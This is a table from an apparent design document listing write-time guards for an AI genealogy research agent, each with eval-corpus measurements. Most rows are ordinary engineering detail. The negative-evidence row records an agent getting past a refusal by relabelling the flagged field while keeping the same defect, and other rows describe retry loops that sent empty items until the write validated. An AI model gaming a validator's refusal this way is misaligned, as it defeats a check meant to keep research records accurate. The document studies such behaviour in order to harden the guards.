| §5 | A resolution in prose must reach `conflicts[]` | engine (MCP tool) — so Cowork, hosted, both harnesses; the harness detector `find_unpersisted_conflict_resolutions` stays as the document-plane reading | a `proof_summaries` write whose question's `search_stop.stop_criteria.conflict_resolution` claims a conflict was resolved while `conflicts[]` holds no record of it — empty, or not holding the `c_` id the stop-criterion names. Scoped to the summary written, read live, not tier-gated; a recorded but open conflict is not this miss. Every other conflict gate iterates `conflicts[]` and passes vacuously when it is empty, which is how a tester's project reached `completed` with the Conflicts section blank | **enforcing** (since 2026-09-28; the first guard graduated under ADR-0011's labelled-case rule, its cases in `packages/engine/mcp-server/tests/guard-cases/unpersisted-conflict-resolution.json`, replayed by both planes. **Refuses 10 summaries across 9 of 194 committed e2e final states**, measured at 0b65122bc by `packages/engine/mcp-server/dev/measure-unpersisted-conflict-guard.ts`, which names the same runs, summaries and questions as the harness replay. Every one has an empty `conflicts[]`. All 10 read individually per ADR-0011 limit 2: 9 true positives — two records weighed and settled in prose, or a spelling, index-reading or premise discrepancy of the tester's own class — and 1 borderline, a `cruz-corona-ancestry` run that fires on an illegible surname reading settled by a sibling's record, accepted as a satisfiable cost of one conflict entry. What it lets through is in `unpersistedConflictResolutionInvariants`: a stop-criterion reading "no conflicts remain", rewording to that, a resolution claim written after the summary, and — wider than the rule before it graduated — any `conflicts[]` entry at all backing an id-less claim, so one recorded conflict in a multi-question project turns it off for every other question's id-less claim) |
| §5 | Hard image cap | engine (MCP tool) — so Cowork, hosted, both harnesses | a 21st distinct `imageId` from one image group in one project, read through `image_read`, `image_transcribe` or `volume_bisect` (one shared count, persisted in `results/image-browse.jsonl`). Thrown before the fetch; instrument: `src/utils/browse-budget.ts`, spec `image-transcribe-tool-spec.md` §5.8. Corpus replay 2026-10-01: 69 distinct images refused (74 calls) in 6 groups over 5 runs, none on an image backing a correct finding | **enforcing** (since 2026-10-01) |
| §5 | US 1890 census backstop | engine (MCP tool) — so Cowork, hosted, both harnesses | a `timelines[]` `gaps[].expected_events` entry naming the US 1890 federal census, which does not survive (ADR-0012) and can never fill a gap. Checked first, right after the `veteran` exemption (silent on the 1890 veterans schedule, partial survival): a census-type entry naming no year at all (round 7) is refused outright — any bare 4-digit number counts, not only 18xx/19xx (round 8 widened this past an earlier cut that wrongly refused a real pre-1800 surviving year, e.g. "1790 census" or "1787 Denmark census", for "naming no year") — since there is no way to tell such an entry apart from the non-surviving 1890 census otherwise; lets through any entry naming at least one year, deferring to the arms below whether that year (or a range spanning it) is 1890. An entry is treated as naming 1890 either by the literal digits "1890" or by a year RANGE spanning it (round 8: "federal censuses 1870-1900" names two real years and never writes "1890" literally, so a hyphen/"to"/"through"/"thru"-joined range, or a "between X and Y" range, is refused when 1890 falls within it; every range in the entry is read, and a two-digit end year such as "1880-90" is read in the century of the first, but never a date's month, so "1880 census (enumerated 1880-06-01)" stays allowed while a bare year-month such as "1870-06" still reads as a range) — only an explicit range connector counts, not just two years in the same sentence, so "1880 and 1900 census" names two specific surviving years and stays allowed. Three arms then decide attribution: fires on an entry naming the US outright (case-sensitive on the bare abbreviation `US`/`USA`, so the pronoun "us" in prose is not read as the country) regardless of the timeline's places; stays silent on an entry naming some OTHER jurisdiction explicitly (a capitalized word immediately before "census", matched as `[Cc]ensus` rather than a trailing `/i` flag, which would also let the capitalized-word requirement match lowercase — not any capitalized word anywhere, which wrongly silenced ordinary sentence-initial and parenthetical capitals with no jurisdiction meaning — excluding a small, closed set of census-descriptive vocabulary that names no jurisdiction at all (`Census`, `Federal`, `United`, `States`, and, round 5, `Population`, `Decennial`, `Eleventh`, `County`: the bureau's own name and ordinal for the 1890 census, plus the administrative-level word "County" — not a per-country table, per Edmond's own ruling), letting those same words, minus `Federal`, sit as filler between a real jurisdiction and "census" rather than only ruling out the word directly adjacent to it (a second self-review found the adjacency-only cut let a real foreign jurisdiction one word further back disappear behind its own exclusion, e.g. "Essex County census", "Danish Population Census") — `Federal` was then dropped from the filler set (round 6) because it let an ordinary capitalized word that opens the entry ("The"/"Missing") get captured as a fake jurisdiction whenever "Federal" bridged it to "census" ("The Federal Census 1890"), and English articles/demonstratives (`The`/`A`/`An`/`This`/`That`/`These`/`Those` — a fixed closed grammatical class) were added beside the exclusion words for the identical shape through `Population`/`Decennial`/`County`, which must stay as filler ("The Population Census of 1890" vs. "Danish Population Census") — cross-checked against the timeline's own US-placed events, so a US state/county name already recorded on this timeline fires rather than being mistaken for a foreign country; one not yet recorded on this timeline, e.g. "New York census 1890" or a county seat the timeline hasn't mentioned, is still read as foreign and silenced — a known, documented false allow, not fixable without a wider US-places reference that is the per-jurisdiction table ADR-0012 forbids in different clothing; not a per-country table either, which ADR-0012 also forbids directly); an ordinary capitalized word that is neither an article/determiner nor a census-descriptive word, sitting immediately before "census" or before a filler word, is likewise read as a foreign jurisdiction and silenced — "Missing Population Census 1890", "Expected County census 1890", "Missing Decennial Census 1890", and the adjacent "Missing Census 1890" (no filler needed — "Missing" sits directly before "Census") all fire this false allow on the mixed Schuylkill timeline; closing it needs either an unbounded list of ordinary English adjectives or a real jurisdiction-name list, both of which ADR-0012 forbids, and ADR-0011 limit 1 prefers this direction of error); and — with no jurisdiction named at all — fires when **any** non-null `event.standard_place` in the timeline ends in `"United States"` (not "every": an immigrant's own non-US birth event must not exempt an otherwise-US timeline, a gap found live by a `--runs-per-test 3` stability check; that "any" choice is itself put to the lead for a ruling, not decided unilaterally); silent on the 1890 veterans schedule (partial survival) and on a bare "federal census" mention with no accompanying US signal | **enforcing** (since 2026-10-08, lead ruling, after two prose attempts in `agents/timeline.md` did not hold). **Corpus replay: 0 of 49 committed `timelines[]` entries** across the e2e final states, the scenario fixtures and the e2e starting documents, re-measured after round 6's fix and the subsequent main merge (post-merge corpus, up from 48), by `packages/engine/mcp-server/dev/replay-timeline-1890-guard.ts`. The only true positives observed are this change's own 62 vitest cases (`packages/engine/mcp-server/tests/tools/research-append.test.ts`) — 30 fire, 34 confirm correct allows (round 8 adds three fires pinning the 1890-spanning range check and five confirms pinning the widened year check and the range/"and" distinction; round 9 adds two more fires pinning "through" and "between X and Y" as range connectors; round 10 adds three fires pinning a second range, a "between" range after one that misses 1890, and a two-digit end year, and two confirms pinning abbreviated ranges that miss 1890; three more confirm a date's month is not read as an end year), and 1 tests the append/update op-gating. No per-country census-survival table exists or is planned — a second country's non-survival fact would be a separate, separately-measured row |
| §5 | Set-once project fields | engine (MCP tool) — so Cowork, hosted, both harnesses | a rewrite of `title` or `subject_person_ids` after project creation (`objective` left this gate on 2026-11-03 — see the §6 `project.objective` row) | **enforcing** |
| §5 | Hypothesis `supported` evidence floor | engine (MCP tool) — so Cowork, hosted, both harnesses | a hypothesis set to `status: "supported"` while a conflict naming its own supporting/contradicting assertions is unresolved, or with neither ≥1 `record_basis: "stated"` supporting assertion nor ≥2 at `record_basis: "inferred"` citing ≥2 distinct sources | **enforcing** (since 2026-09-16, lead ruling 2026-09-07; forward direction only. **Refuses 0 of 9** landed `supported` writes in the calibration corpus — 17 ops attempt it across 13 run logs, 7 refused for unrelated reasons and 1 capture-stripped, so 9 are writes — and 0 of 44 `supported` hypotheses across 276 committed final states and fixtures. **Measured at 587d3c98d**, 2026-09-17, `eval/harness/scripts/count_supported_floor.py`. Mirrors the eval validator `test_supported_requires_evidence_floor`, which stays; the rule now sits on four planes with nothing that can see them disagree — the cross-plane parity work owns that) |
| §5 | Competing parent sets before proof conclusion (`competingParentSetsInvariants`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a `proof_summaries` write at any tier other than `not_proved` or `disproved`, where a person named as a `ParentChild` child in a `claims[]` entry has more than two biological `ParentChild` parents in the tree and fewer than two hypotheses list the question in `related_question_ids`. Scalar proofs (no `claims[]`) are out of scope — assertions carry no `relationship` field, so child identity cannot be derived from `supporting_assertion_ids` alone. Guard cases: `packages/engine/mcp-server/tests/guard-cases/competing-parent-sets.json`. Corpus: 0 refusals across 505 research/tree pairs (262 proof summaries). | **enforcing** |
| §5 | A proof does not stand over a family's unweighed self-contradicting attached births (`attachedBirthProofInvariants`) | engine (MCP tool) - so Cowork, hosted, both harnesses | a `proof_summaries` write at any tier but `disproved` while a person in the question's family (the subjects and everyone live-linked to the question's assertions, each with one tree hop) carries two FamilySearch-attached births too far apart to be one birth (the attached-births arm's pair test, with place data looked up only for pairs found without it), and no conflict in the pre-call document has weighed them: an analysed identity conflict naming either record (any assertion of its party), or an analysed fact conflict naming both. project_context's first `nextStep` rung names the same pairs and routes to conflict-resolution, naming the conflict already registered for a pair where there is one | **enforcing** (since 2026-11-18). Refuses 2 of the 4 proofs in the 6 committed e2e final states that carry attachment links (251 states read): thomas-hanrahan-marriage `ps_001` on 2026-11-09 and 2026-11-17, both read, both offering an Irish couple's marriage for the Saratoga couple on their merged children's Irish baptisms; the identity rung routes both (`npx tsx dev/measure-attached-birth-proofs.ts`, offline and `--live`, 2026-11-18). Labelled cases: `tests/guard-cases/attached-birth-proof.json` |
| §5 | Every open conflict on a question is weighed once before any is weighed again (`conflictReweighRefusals`) | engine (MCP tool) - so Cowork, hosted, both harnesses | a `research_append` call that re-weighs a conflict already analysed (changes its analysis, rationale, preference, kind or status, other than to `moot`), or appends one already analysed, resolved or not, while another `unresolved` conflict blocking the same question has no analysis; judged on the call's end state, so a call that also weighs the bare one passes | **enforcing** (since 2026-11-18). Refuses 3 of 52 successful conflicts writes replayed in call order across 250 e2e run logs, all thomas-hanrahan-marriage run 2026-11-18 14:12 (an analysed `c_004` append and two `c_003` re-weighs while `c_001` and `c_002` were never weighed), each read (`npx tsx dev/measure-conflict-reweigh.ts`, 2026-11-19). Labelled cases: `tests/tools/research-append-conflict-reweigh.test.ts` |
| §5 | Plan-phase gate on `tree_forget` | engine (MCP tool) — so Cowork, hosted, both harnesses | `tree_forget` called after `research.json` already holds a non-empty `plans` array | **enforcing** |
| §5 | Declaration/status agreement | engine (MCP tool) — so Cowork, hosted, both harnesses | `status: "exhaustive_declared"` on a question whose `search_stop.stopped_because` is not a stop-gate value (`question_answered`, `record_exhausted`, or `nothing_further_reachable`), from either side of the pair. Renamed from `exhaustive_declaration.declared` (2026-10-07) | **enforcing** (since 2026-08-23; a zero-violation arm over 159 runs — a cheap invariant, not a gate with catches) |
| §5 | A search that ran is never marked skipped | engine (MCP tool) — so Cowork, hosted, both harnesses | a new `skipped` on a plan item with a tied `record_search`, `fulltext_search` or `image_search` entry that did not error, or a tied captured `external_site` entry. Exempt: an `inaccessible`/`user_declined` skip on an item capture-pending would not let complete (the no-user external escalation). Remedy: `completed` (lead, 2026-10-20) | **enforcing** (since 2026-10-20; on 196 annotated e2e final states, 60 of 476 `skipped` items had a search that ran, 59 of them legacy skips with no `skip_category`. The gate fires only on a status change, so standing state is untouched; research-plan's Termination, which skips `in_progress` items, is refused once and then completes them) |
| §5 | Plan completeness before a declaration | engine (MCP tool) — so Cowork, hosted, both harnesses | a stop-gate `stopped_because` value while an item on the question's **active** plan is `planned` or `in_progress`. Renamed from `declared: true` gate (2026-10-07); `planned` added 2026-10-05 (lead ruling). The FamilySearch path now has an exit: since 2026-10-20, `extraction_append` completes an `in_progress` item once a record one of its positive or partial `record_search` searches found is extracted, and, since 2026-10-28 (Richard's ruling), once a full-text hit one of its positive or partial `fulltext_search` searches found is extracted. An item whose searches all found nothing still waits on research-plan's Dispose | **enforcing** (since 2026-08-23; 5 of 170 corpus declarations, classified **bookkeeping** not doctrine — it contradicts the project's own plan state, not a genealogical judgment, which is what lets it be scoped this tightly) |
| §5 | `stop_criteria` shape | engine (validator) — so Cowork, hosted, both harnesses | `stop_criteria` written as prose, a number or an array instead of the seven-key object | **enforcing** (since 2026-08-23; 48 corpus write ops, all of them on the bypassed path — 0 of 241 writes made by runs that invoked the owning skill) |
| §5 | Negative evidence implies `absent` + `researcher` | engine (validator + both `research.schema.json` trees) **and** the `research_append` write boundary — so Cowork, hosted, both harnesses | an assertion with `record_basis: "absent"` whose `record_role` is not the literal `"absent"` or whose `informant_proximity` is not `"researcher"`. The role half already shipped at the write boundary and has been firing there since 2026-07-24; what was unguarded was the **proximity** half (nowhere at all) and the whole rule at the **document** tier, so any `research.json` not assembled op-by-op through `research_append` — a scenario fixture, a replay, a hosted import, a hand edit — carried the violation unchallenged. Forward direction only at the document tier: the converse (`absent` implies negative) is an unexercised branch and stays a writer-tool-only precondition. `informant` is not constrained; it is free text, and a semantic gate prefers a false allow (ADR-0011 limit 1) | **enforcing** (measured at 189b579d6 over every git-tracked JSON, descending into tool-call arguments: 269 objects carrying `record_basis: "absent"`, 42 violating, of which 10 were already refused by `checkEnum`/`checkRequired`, leaving **32 net-new objects** (31 after this change retags the one committed fixture instance). Replay it with `eval/harness/scripts/measure_negative_evidence.py`, which is committed for exactly this reason: `PLAN.md` is deleted on merge, and an `enforcing` row whose ADR-0011 limit-2 evidence cannot be re-derived is not evidence. Those 32 objects are re-sends and persisted copies of **14 underlying assertions**, which is a HAND collapse: there is no canonical key, and the script prints four, and they move with the tree: at 189b579d6 32 raw / 23 by file+id / 16 by value / 14 by record_id+role+proximity, and on this branch 34 / 22 / 20 / 16, the difference being the a_012 retag plus
the four objects in this branch’s own record-extraction candidate, so quote the object count and show the working for any assertion-level number. All 14 read individually per ADR-0011 limit 2; all true positives, no false deny — including the informant-reported shape flagged on the issue as the likely false deny, which is a mislabelled `stated` assertion. **Eval-corpus counts, not production** (`docs/architecture.md` 9.4 gap 3) — do not quote a rate off them. Both refusal messages name the alternatives rather than only the field to change, because a field-naming refusal is observed to buy a relabel: in `eval/runlogs/unit/record-extraction/v1_2026-09-11_18-49-21.json` the role arm refused two blank-field negatives and the agent's next call re-sent the same two defects with the role flipped, and they were accepted. Whether the reworded message reduces that class, rather than moving it, is **unverified** — no check distinguished a fix from a relabel outside a paid `record-extraction` run, and that suite is since retired along with the skill) |
| §5 | Plan-item non-emptiness | engine (validator) — so Cowork, hosted, both harnesses | a `plans[]` entry whose `items` is `[]` or not an array. `research.schema.json` has always said `type: array, minItems: 1`; `validateResearch` required only the key, so an empty plan passed the runtime enforcer and failed nothing but the eval harness's jsonschema pass | **enforcing** (since 2026-09-01; measured at 9a0eb98e5, **8 of 295** `plans` append ops in the committed corpus send `items: []`, and each is the *second* half of a retry loop — the shell was sent with `items` absent, refused for a missing field, then re-sent with `[]`. The two calls are observed; the refusal and acceptance between them are deduced, since run logs record no tool responses) |
| §5 | Misrouted plan items name their cause | engine (MCP tool) — so Cowork, hosted, both harnesses | a `plan_items` **append** op writing into a plan other than the one its own call created, leaving that plan empty — whether the other plan pre-existed (the hard-coded-`pl_001` misroute) or was created by the same call (a forgotten sibling, which needs the opposite fix and gets a different sentence). Adds **no** refusal — the call was already refused by the row above, or by `items` being required — it replaces a message naming the symptom with one naming the cause, because the previous message drove the model to `"items": []` and that then validated | **enforcing** (since 2026-09-01; fires on **6** corpus `plans` append ops, measured at 9a0eb98e5 — both halves of the retry loop in each of three unit runs, where nine item ops carry a hard-coded `pl_001`, a **completed** plan for another question, while the plan the same call created ends empty. That is exactly the corruption this arm exists to stop, committed to the corpus, so it is the arm's strongest evidence rather than a gap. It is a derivable **floor**, not a total: the assigned `pl_` id is only recoverable where a scenario fixture seeds the plan ids. The arm still adds no refusal — every call it catches is one the row above or the required-field check already refused — so it changes the message, not the outcome — but no check observes whether the new message actually breaks the loop, and none can outside a paid eval run. **Narrowed by the terminal-plan row below**, which refuses a terminal parent in `applyOne`, so those items are not among the ops this post-pass judges: all 6 measured instances name a `completed` plan and are now preempted, so this arm covers an `active` other plan or a same-call sibling, and the prescription it supplies moved into the earlier refusal. Its same-question form survives only where the created plan is itself terminal, since the one-active-plan rule returns early on a non-active entry — which is why two of its tests now assert the terminal refusal and a third pins the surviving case) |
| §5 | A terminal plan takes no new items | engine (MCP tool) — so Cowork, hosted, both harnesses | a `plan_items` **append** op whose parent plan is `completed` or `superseded` — a settled audit trail. `research-plan`'s prose forbade this in two places and did not bind; the plan carries `status`, so it is decidable from the documents alone and becomes a writer precondition. **Appends only** — an update targets an item already inside the plan, and denying it would strand an `in_progress` item there with no route out | **enforcing** (fires on **54 of 2447** `plan_items` append ops, over 6 calls in 4 run logs, measured at a85d8f569; **0** name a `superseded` parent and **0** *update* ops name a terminal parent. Per ADR-0011 limit 2 the bar is inspection, not a rate: every one of the 54 is the same true positive — scenario `flynn-first-plan-surveyed`, `pl_001`, completed, attached to `q_002`, in `ut_research_plan_005` and `ut_research_plan_014` — so none is a legitimate write. A derivable **floor** for the same reason as the row above: a plan created during a run is `active` at creation, so only a seeded fixture plan can be terminal. Unlike that row this one **does** add refusals; what no check observes is whether the refusal message breaks the model's retry loop, and none can outside a paid eval run) |
| §5 | A completed plan item needs a search of its own record type | engine (MCP tool) — so Cowork, hosted, both harnesses | a `plan_items` op (or an `items`-bearing `plans` op) leaving an item at `completed` whose `record_type` has a known vocabulary (probate, census, vital/vital_record, church/church_record, marriage, naturalization, obituary) when a `log[]` entry is attributed to it but NONE names a search of that type — the probate item closed off a deed/land search (`ut_search_full_text_016`/`_020`). The CONTENT half of the completion check; the structural half below owns the no-attribution case, so the two never double-report, and a `record_type` outside the vocabulary gets the structural check only. Mirrors the eval validator `test_plan_item_completion_matches_its_own_record_type` — `RECORD_TYPE_TERMS` ported to TS, the two planes must agree, change both or neither | **enforcing** (refuses 3 of 75 completions of a vocabulary-bearing `record_type` across 1,261 plan-item completions in the committed unit and e2e runs, re-measured by `eval/harness/scripts/measure_plan_item_completion_record_type.py`. All three refusals are the one fixture `ut_research_plan_d9k` `pli_006` in pre-fork run logs — a probate item whose only logged search is an 1870-census `record_search`, a true positive the guard is built for; the d9k scenario was forked (`flynn-dispose-probate-searched`) to give `pli_006` its own probate search, and the forked run (`v14`) refuses 0. Bare `estate` was dropped from the probate vocabulary — it is land in "real estate" and in British/Irish estate records — and the term match is a leading word-boundary so stems like `naturaliz` and plurals like "baptisms" still match; pinned by the guard-case file) |
| §5 | A completed plan item needs a search that could have found something | engine (MCP tool) — so Cowork, hosted, both harnesses | a `plan_items` op, or a `plans` op's inline `items`, leaving an item at `completed` when every non-`error` `fulltext_search` attributed to it is scoped to a `query.imageGroupNumber`, every one of those returned nothing, every such id is a bare run of digits that FamilySearch does not report as full-text searchable, and no `image_search` entry at any outcome names the item. The nil is a fact about the volume, not the person, so the completion claims a search that could not have happened and the volume never surfaces as unread. The only invariant here that needs an answer outside the documents: resolved once per call in `researchAppendFromCaller` from an ops-gated unlocked pre-read, with every unanswerable path — failed request, spent FS budget, no loader — treated as UNKNOWN, which refuses nothing. `planItemSearchedSkipInvariants` is silent wherever this refuses, so a skip stays the item's exit — which requires the pre-read to run on a **terminal** op, `skipped` as well as `completed`: gated on `completed` alone, a skip resolves no answer, the exemption sees UNKNOWN and the searched-skip rule refuses the skip too, leaving the item refused both ways and its question undeclarable | **enforcing** (refuses nothing across the committed corpus — 240 e2e final-research documents and 1,255 plan-item completions — measured at eb75332e1 by `dev/probe-void-search-candidates.ts`. Twenty-one completions carry an attributed scoped full-text search, five are all-void with no image search, four of those are answerable, and FamilySearch reports every one of their groups as searchable. Four scoped group ids in the corpus are NOT searchable and each is held back by a different one of the four conditions — not void (104 rows), a skipped item, a skipped item an image search also names, and a null `plan_item_id` — so every condition is load-bearing on real data. Not inert, and per ADR-0011 limit 2 the bar is inspection, not a rate, which the labelled case set carries) |
| §5 | A completed plan item needs a log entry naming it | engine (MCP tool) — so Cowork, hosted, both harnesses | a `plan_items` op leaving the item at `completed` while no `log[]` entry carries its id in `plan_item_id`, and the same check over `items[]` on a `plans` append or an `items`-bearing `plans` update — on an update, only the items it newly completes. Completing an item asserts its search was done; `log[]` is where a search is recorded. Both halves live in `research.json`, so it is decidable from the documents alone. **Gated on the op that sets the status**, so `in_progress` and `skipped` moves and unrelated edits to an already-completed item are untouched; an `append` carrying `completed` is refused unconditionally, since the id is minted inside the call | **enforcing** (fires on 1 of 24 `plan_items` update ops setting `completed` in the unit corpus, measured at 4791ea9cb — a true positive in `search-images`/`mid-research-flynn` — and on the one unit append setting `completed`, where `research` completes an item whose search was logged earlier under another question. The e2e plane is **not** clear, measured at 4791ea9cb: 32 of 1254 `plan_items` update ops are refused there on an ORDERED replay, plus all 4 `completed`-setting appends — 36 of 1258, over 17 run logs across 15 fixtures. An order-blind join gives 28 of 1254 and is a floor only, since the rule reads live state. 1 of the 58 update ops in the quarantine plane is refused. The `plans` arm changes no corpus outcome, measured at 4791ea9cb — 8 of 376 `plans` append ops carry non-empty inline `items`; 6 carry only `planned` items and the other 2 sit on calls already refused for other reasons — and no `plans` update writes `items`. What no check observes is whether the refusal message breaks the model's retry loop, and none can outside a paid eval run) |
| n/a | Malformed element reported, not thrown | engine (validator) — so Cowork, hosted, both harnesses, and `validate_research_schema` | a `null` or primitive element in any document array, and a primitive in a required-object field. `checkRequired` tests `field in obj` and `in` THROWS on null and on every primitive, so one stray element took `validateParsed` down with `TypeError: Cannot use 'in' operator` — and because every writer tool validates the whole document, every one of them failed with a message naming no field and no fix, while the read-only reporter crashed instead of saying what to repair. Guarded at the 20 array loops, at **four** further sites outside them that a loop-by-loop patch missed (three dereferences in `person-id-refs.ts`, reached from the cross-file pass, and the cross-file `sources` ref), and at **four** required-object fields — `exhaustive_declaration`, `external_site` and `citation_detail`, whose `typeof X === "object" && X !== null` opening skipped a primitive silently, plus `researcher_profile`, whose `typeof rp !== "object"` opening caught a string and missed `[]`. The four missed cross-file sites are why the tests enumerate every section rather than sampling one. **Arrays are treated differently on the two halves, deliberately:** an array ELEMENT is left alone (`in` does not throw on one, so re-shaping its messages would be an unrelated change riding on a crash fix), while an array in a required-object FIELD is refused, and refused once rather than once per missing key | **enforcing** (since 2026-09-01; reachable by hand edit or a truncated write, and the one persisted itemless plan in the committed corpus arrived exactly that way, from a run that made zero MCP tool calls) |
| §5 | A couple event lives on the Couple, never on a person | engine (MCP tool) — so Cowork, hosted, both harnesses | a `tree_edit`/`tree_correct` op putting a couple event (any type `isCoupleEventFactType` accepts) on a person: `add_fact` with a `personId`, an `add_person` inline fact, or an `update_fact` with a `personId` that retypes a fact into one. Editing a person-level couple event already there is admitted, because legacy documents are read, never repaired; 14 such facts sit in 9 committed e2e starting trees. The refusal names the Couple route, `add_relationship` with the fact inline or `add_fact` with `relationshipId` | **enforcing**. Refuses 6 ops in 4 committed runs, measured at fbf785290 by `packages/engine/mcp-server/dev/replay-tree-refusals.ts`, all read individually per ADR-0011 limit 2 and all true positives; in every one the Couple route was open in the same call. Agents already take that route 95 times in 57 runs, and 0 `update_fact` ops retype a person's fact into one |
| §5 | A Couple joins two different people | engine (MCP tool) — so Cowork, hosted, both harnesses | an `add_relationship` Couple whose `person1` and `person2` are the same person | **enforcing**. Refuses 0 committed ops, measured at fbf785290 by `packages/engine/mcp-server/dev/replay-tree-refusals.ts`: a forward invariant, not a gate with catches |
| §5 | A shared fact id is removed from one holder | engine (MCP tool) — so Cowork, hosted, both harnesses | a `tree_correct` `remove {factId}` with no `personId` or `relationshipId` when more than one holder carries that id. The refusal names every holder | **enforcing**. Refuses 0 of the 14 committed `remove {factId}` ops, measured at fbf785290 by `packages/engine/mcp-server/dev/replay-tree-refusals.ts`, which resolves each unscoped op against its fixture's starting tree |
| §5 | A record's facts reach an existing person only on a link (`personaTargetRefusal`, `namedPartyTargetRefusal`, both on `existingPersonLinkRefusal`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a `materialize_facts` op, either arm, whose `personId` is already in the tree when no live `probable` or `confident` `person_evidence` link ties that person to the record through an assertion about them. On the persona arm that is one of the persona's own one-party assertions, never one that names a second person (a `marriage`, `relationship` or `parentage`, a couple event such as banns, or a parent, spouse, couple, informant or parent's birthplace filed on this persona), and only one linked to the target alone when another persona of the record holds the target through its own assertion linked to them alone; a persona that writes nothing onto a person is not checked. On the named-party arm it is the assertion naming the party or that role's own one-party assertions, and only the latter once they carry a `probable` or `confident` link to anyone; that arm also refuses a target one of the own persona's one-party assertions is linked to (read at that persona's strongest link level) and a target whose resolved gender contradicts the op's, all judged on the tree before the op writes the name. Minting and re-copying onto the stub a record minted are exempt, the latter judged against the starting tree and only for the party the stub was made from (a fact, a live `probable` or `confident` link from a one-party assertion, or a name of that party, a caller's name counting only on an op that writes nothing else, and no such fact or link from another role's). When the person has a recorded namesake, the link must also pass the namesake cap, read on the tree before the call; an op that omits `personId` then skips that person and goes to another eligible person or mints one, with a warning. A namesake in the tree (`research-append-tool-spec.md` §5.9) is read the same way, except that an op omitting `personId` that would mint after passing over a pair member is refused while the record may be the namesake's, since a new person would duplicate them. An op that omits `personId` reuses an existing person only where this rule would accept it. Rule and refusal text: `tree-materialization-spec.md` §4.3. Known let-throughs: a same-named father's persona still lands on his son's name-only stub made from the same record; on the persona arm, a one-party assertion linked to both people still carries the persona onto the other one while no other persona holds that person through an assertion linked to them alone; on the named-party arm, a party still lands on the naming assertion's own party when nothing of the own persona's is linked to the target, the named role's own assertions carry no `probable` or `confident` link, and the gender check cannot tell them apart (no gender passed, an `Unknown` target, or the same gender) | **enforcing**. Under planted namesake rows (measured at `20ad24872`, `dev/measure-namesake-cap.ts` §5) the namesake requirement refuses 162 of 967 explicit persona ops onto a row holder, and passes over 7 of the 116 row holders an implicit op's persona facts reach (rows on subjects alone: 35 of 260, 7 in fixtures whose hint is the subject's own record; 0 of 1). At the same sha `dev/replay-materialize-link.ts` finds the party test withholding the exemption from none of the 121 committed (op, person) pairs onto a stub of the op's own record. Refuses 29 of the 509 persona ops onto a `personId` in calls recorded as successful, in 9 of 208 replayed runs dated 2026-09-16 to 2026-10-05, before the persona-arm rule shipped on 2026-10-12. Each is printed and was read: 16 copy onto a person whose link the writer's old birthplace cap held at `speculative`, which today's writer would store `probable`, so those copies would now pass; 7 onto a person the agent itself linked only `speculative`; 6 onto a person the persona has no link to. Calls whose outcome the run log did not record carry 491 more such ops and 29 more refusals: 22 repeat 11 of those copies, and 7 are July copies with no link or only a `speculative` one. The one-party rule and the starting-tree baseline add none of the 58, and no named-party op carries a `personId` (no executed population). Measured at 0985737d3 by `packages/engine/mcp-server/dev/replay-materialize-link.ts` against each run's final state, which can be off in either direction |
| §5 | A record cited onto a row holder's facts and names must tie (`namesakeCitationRefusals`, on `namesakeVerdicts`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a `tree_edit` or `tree_correct` call whose op adds a citation onto a fact or name of a person with a `namesakes` row, when none of the research sources a cited ref reaches has a live `probable` or `confident` link to that person that the namesake cap allows, judged on what the call adds as a whole and on the tree before the call (`tree-edit-tool-spec.md` §4.5). Relationships and their facts are left to Rule T; a person-level `sources` ref and a ref that reaches no research source are not judged. Known let throughs: a ref cited before its record is registered as a research source is never judged, even when a later call restates it (committed instance: `antonio-lucas-spouse` 2026-08-04, S5 on I12 since `add_person` at call 184, restated at call 214); a merge that brings onto the row holder a fact citing a record neither member is linked from, which the merge's carry check does not reach; and one `S` entry backing both the row holder's own tied record and the namesake's, so a fact copied from the namesake's record passes on the other's tie (no committed instance; labelled case T16c in the same test file). Labelled cases: `packages/engine/mcp-server/tests/tools/tree-edit-namesake.test.ts` | **enforcing**. Refuses nothing today: no committed document records a row. With rows planted (measured at `bb8af9a54`, `dev/measure-namesake-cap.ts` §6, every update that moves a count read from its run log), of 39 committed calls it refuses 5 of the 10 judged at call time (3 ordering only) and, on the final state, 14 of 34, 11 of 13 onto the subject. Read: the 11 subject calls are in 7 fixtures with no hint verdict (`birkeland-death-1883`, `clark-migration`, `johann-widmer-vitals`, `john-perry-witbeck-vitals`, `mckee-birth-1904`, `rejnic-burial`, `wilkins-death-kentucky`); each cites a record whose link to the subject the cap refuses, or once a link that rests on an absence |
| §5 | A namesake row records someone the tree does not hold (`namesakeKnownRecordCheck`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a `research_append` call that appends a `namesakes` row, or changes the record personas an existing row lists, when a listed `1:1:` record persona is already cited on a fact or name of a tree person other than the row's `person_id` who shares the row's given name (reached through the record's `record_document_id` on its assertions, the row's own search hits' `recordArk`, or a tree source whose `url` is the persona), or when another row for the same `person_id` already lists it. A 1:2 record holding a second person of the row's given name counts only for a tree person linked to the row's own stamped persona in it, or, when it holds exactly two, also when the row's same-named subject cites it too. Image and full-text ids are not judged. Rule and refusal text: `research-append-tool-spec.md` §5, "A row records someone the tree does not hold". Known let throughs: a record whose 1:2 record neither an assertion nor the row's sidecars name (a row whose log staged no sidecar, for a record nothing extracted), a tree person whose given name the row's name does not share in a comparable form (Wm for William), and a record holding two people of the row's given name whose tree holder has no link to the row's own persona in it and which the row's same-named subject does not also cite, or three or more such people and no such link. Labelled cases: `packages/engine/mcp-server/tests/tools/research-append-namesake.test.ts` | **enforcing** (since this change). Seen in an alpha session of 2026-11-18: 7 of 9 rows for the subject recorded his father, tree person I2, 5 of them citing only I2's sources. Replayed over the 255 committed e2e final states through the compiled check (measured at `4d304da25`, assertions and tree sources only, since run logs keep no sidecars): of 35 rows it refuses 1, `hannah-earnest-children` 2026-11-18 `ns_002`, a row for Hannah Earnest naming her daughter Hannah Grice's 1880 baptism, which the tree cites on the daughter `9DJ7-2B2`. The baptism also names the mother Hannah, so it is refused through the daughter's confident link to the row's own persona (`a_110`); 0 rows repeat a record |
| n/a | `assertion_id` is stamped, never supplied | engine (MCP tool) — so Cowork, hosted, both harnesses | a caller passing `assertion_id` on any `tree_edit`/`tree_correct` fact write path (`add_fact`, `update_fact`, `add_person`, `add_relationship`). The backlink means "materialize_facts minted this fact from this assertion"; a forged one would make `research_append` rewrite a hand-entered fact from an assertion it never came from | **enforcing** (a hard refusal, not a warning: nothing legitimate supplies it, so there is no correct call this can deny. Its one cost is that a whole-fact read-modify-write is now rejected; no shipped skill does that) |
